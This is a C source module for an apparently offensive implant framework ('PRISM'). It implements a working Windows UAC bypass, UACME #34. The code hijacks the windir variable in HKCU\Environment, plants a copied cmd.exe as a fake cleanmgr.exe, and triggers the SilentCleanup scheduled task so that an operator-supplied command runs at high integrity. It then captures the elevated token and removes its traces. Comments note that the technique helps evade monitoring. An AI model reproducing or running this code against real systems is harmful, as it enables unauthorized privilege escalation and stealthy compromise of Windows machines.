#include "../../module_interface.h"
#include "../shared/elev_helpers.c"
#include <bcrypt.h>

// UACME #34 — Environment variable expansion via DiskCleanup scheduled task
//
// The SilentCleanup scheduled task runs with highest privileges and expands
// environment variables in its command path: %windir%\system32\cleanmgr.exe
// By setting %windir% to a controlled path, we redirect execution to our
// payload. This is a different technique class from registry hijacking —
// useful when registry-based bypasses are monitored.

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "uac_diskcleanup",
    .description = "UAC bypass via DiskCleanup env var expansion (UACME #34)"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    char cmd[1024];
    DWORD copy_len;
    if (args && args_len > 0) {
        copy_len = min(args_len, sizeof(cmd) - 1);
        memcpy(cmd, args, copy_len);
        cmd[copy_len] = '\0';
    } else {
        // Default silent payload: write whoami/groups, then idle so the
        // implant can find the elevated cleanmgr-spawned cmd.exe and
        // capture its token.
        _snprintf(cmd, sizeof(cmd), "cmd.exe /c whoami /groups > \"" ELEV_PROOF_PATH "\" & ping -n 25 127.0.0.1 >nul");
        copy_len = (DWORD)strlen(cmd);
    }
    (void)copy_len;

    // Create temp directory structure mimicking %windir%/system32.
    // _snprintf, not wsprintfA — USER32's wsprintfA doesn't support
    // %02x and the previous build crashed the implant on this line.
    char temp_dir[MAX_PATH];
    GetTempPathA(sizeof(temp_dir), temp_dir);

    char fake_windir[MAX_PATH];
    BYTE rand[4];
    BCryptGenRandom(NULL, rand, sizeof(rand), BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    _snprintf(fake_windir, sizeof(fake_windir), "%sprism_%02x%02x", temp_dir, rand[0], rand[1]);

    char fake_sys32[MAX_PATH];
    _snprintf(fake_sys32, sizeof(fake_sys32), "%s\\system32", fake_windir);

    CreateDirectoryA(fake_windir, NULL);
    CreateDirectoryA(fake_sys32, NULL);

    // Drop cmd.exe as our fake cleanmgr.exe and a .cmd wrapper that
    // runs the operator-supplied command. The SilentCleanup task
    // expands %windir%\system32\cleanmgr.exe, executes our copy of
    // cmd.exe (high integrity), which finds cleanmgr.cmd next to it
    // and runs the operator's command.
    char payload_path[MAX_PATH];
    _snprintf(payload_path, sizeof(payload_path), "%s\\cleanmgr.exe", fake_sys32);

    char real_cmd[MAX_PATH];
    GetSystemDirectoryA(real_cmd, sizeof(real_cmd));
    strcat(real_cmd, "\\cmd.exe");
    CopyFileA(real_cmd, payload_path, FALSE);

    char bat_path[MAX_PATH];
    _snprintf(bat_path, sizeof(bat_path), "%s\\cleanmgr.cmd", fake_sys32);

    char launcher[2048];
    _snprintf(launcher, sizeof(launcher),
        "@echo off\r\nstart \"\" /B %s\r\nexit /B 0\r\n", cmd);

    HANDLE hFile = CreateFileA(bat_path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        DWORD written;
        WriteFile(hFile, launcher, (DWORD)strlen(launcher), &written, NULL);
        CloseHandle(hFile);
    }

    // Persist the hijack in HKCU\Environment (NOT SetEnvironmentVariable).
    // The SilentCleanup task is scheduled by Task Scheduler in a fresh
    // logon session — it reads the user environment from this registry
    // key, not from our process's env block. Setting the variable in
    // HKCU\Environment is what UACME #34 actually does.
    HKEY hEnv;
    char original_windir[MAX_PATH] = {0};
    DWORD orig_size = sizeof(original_windir);
    DWORD orig_type = 0;

    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Environment", 0, KEY_READ | KEY_WRITE, &hEnv) != ERROR_SUCCESS) {
        const char* err = "open HKCU\\Environment failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Snapshot the original value so we can restore it.
    RegQueryValueExA(hEnv, "windir", NULL, &orig_type, (BYTE*)original_windir, &orig_size);
    RegSetValueExA(hEnv, "windir", 0, REG_EXPAND_SZ, (BYTE*)fake_windir, (DWORD)strlen(fake_windir) + 1);

    // Broadcast WM_SETTINGCHANGE so userenv picks up the new value
    // before the scheduled task snapshots it.
    SendMessageTimeoutA(HWND_BROADCAST, WM_SETTINGCHANGE, 0, (LPARAM)"Environment", SMTO_ABORTIFHUNG, 2000, NULL);

    // Trigger the SilentCleanup scheduled task. Don't restore windir
    // before this — schtasks spawns cleanmgr.exe in a child of the
    // task scheduler host which already cached the old value; we need
    // the registry value to stay hijacked until cleanmgr.exe is
    // started, which happens within a few seconds of the trigger.
    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = { 0 };
    char schtasks_cmd[] = "schtasks /Run /TN \"\\Microsoft\\Windows\\DiskCleanup\\SilentCleanup\" /I";

    BOOL ok = CreateProcessA(NULL, schtasks_cmd, NULL, NULL, FALSE,
                             CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

    // Wait for schtasks to finish (it returns after queuing the task).
    if (ok) {
        WaitForSingleObject(pi.hProcess, 15000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }

    // Give the elevated cleanmgr.exe time to launch and run our .cmd,
    // THEN restore the registry value.
    Sleep(8000);

    if (original_windir[0])
        RegSetValueExA(hEnv, "windir", 0, orig_type, (BYTE*)original_windir, (DWORD)strlen(original_windir) + 1);
    else
        RegDeleteValueA(hEnv, "windir");
    RegCloseKey(hEnv);

    SendMessageTimeoutA(HWND_BROADCAST, WM_SETTINGCHANGE, 0, (LPARAM)"Environment", SMTO_ABORTIFHUNG, 2000, NULL);

    // The SilentCleanup task runs cleanmgr.exe directly — that's the
    // elevated child we capture, not cmd.exe.
    Sleep(5000);
    elev_wait_and_capture_token("cleanmgr.exe", 30000);

    // Defer file cleanup so the elevated process has time to load them.
    Sleep(2000);
    DeleteFileA(payload_path);
    DeleteFileA(bat_path);
    RemoveDirectoryA(fake_sys32);
    RemoveDirectoryA(fake_windir);

    if (!ok) {
        const char* err = "schtasks trigger failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char result[256];
    int len = _snprintf(result, sizeof(result), "elevated via DiskCleanup SilentCleanup task (env var hijack)");
    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}
